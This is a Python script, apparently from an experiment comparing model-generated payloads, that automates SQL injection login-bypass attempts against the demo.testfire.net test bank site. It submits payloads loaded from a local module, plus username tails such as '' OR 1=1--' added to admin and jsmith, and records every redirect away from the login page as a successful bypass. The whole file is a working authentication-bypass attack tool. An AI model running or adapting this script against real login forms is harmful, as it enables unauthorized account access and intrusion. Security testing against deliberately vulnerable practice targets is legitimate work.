"""矩阵：载荷 × 密码 × 是否带用户名前缀，找真能绕过的组合。"""

import importlib.util
import sys
import time
from pathlib import Path

sys.stdout.reconfigure(encoding="utf-8")
BASE = Path(r"C:\Heisenberg\对比实验\jobs\t14-real\base")

T = "http://demo.testfire.net"
UA = "Mozilla/5.0 Chrome/131.0.0.0"


def load(name):
    spec = importlib.util.spec_from_file_location(f"m_{name}", BASE / f"{name}.py")
    m = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(m)
    return m


class NoRedir(__import__("urllib.request").request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


def attempt(uid, pw):
    import http.cookiejar
    import urllib.error
    import urllib.parse
    import urllib.request
    cj = http.cookiejar.CookieJar()
    op = urllib.request.build_opener(
        urllib.request.HTTPCookieProcessor(cj), NoRedir())
    op.addheaders = [("User-Agent", UA)]
    op.open(T + "/login.jsp", timeout=25).read()
    body = urllib.parse.urlencode({"uid": uid, "passw": pw,
                                   "btnSubmit": "Login"}).encode()
    req = urllib.request.Request(T + "/doLogin", data=body, headers={
        "Content-Type": "application/x-www-form-urlencoded",
        "Referer": T + "/login.jsp"})
    try:
        r = op.open(req, timeout=25)
        return r.status, (r.headers.get("Location") or "")
    except urllib.error.HTTPError as e:
        return e.code, (e.headers.get("Location") or "")


pay = load("payloads")
pls = pay.sqli()
users = ["admin", "jsmith", "jdoe"]

print(f"载荷集（模型产出，{len(pls)} 个）: {pls}\n")
wins = []
for p in pls:
    for pw in ("x", "", "1", "admin"):
        st, loc = attempt(p, pw)
        win = st == 302 and loc and "login.jsp" not in loc
        if win:
            wins.append((p, pw, loc))
            print(f"  WIN  {p!r:22} pw={pw!r:8} -> {loc}")
        time.sleep(0.25)

print(f"\n-- 载荷单独使用：{len(wins)} 次绕过")

print("\n== 用户名前缀 + 载荷")
for u in users:
    for tail in ("'--", "'-- ", "'#", "' OR 1=1--", "' OR '1'='1'--", "')--"):
        uid = u + tail
        st, loc = attempt(uid, "x")
        win = st == 302 and loc and "login.jsp" not in loc
        print(f"  {uid!r:24} -> {st} {loc or '-':22} {'<<< WIN' if win else ''}")
        if win:
            wins.append((uid, "x", loc))
        time.sleep(0.25)

print(f"\n合计 {len(wins)} 个绕过组合")
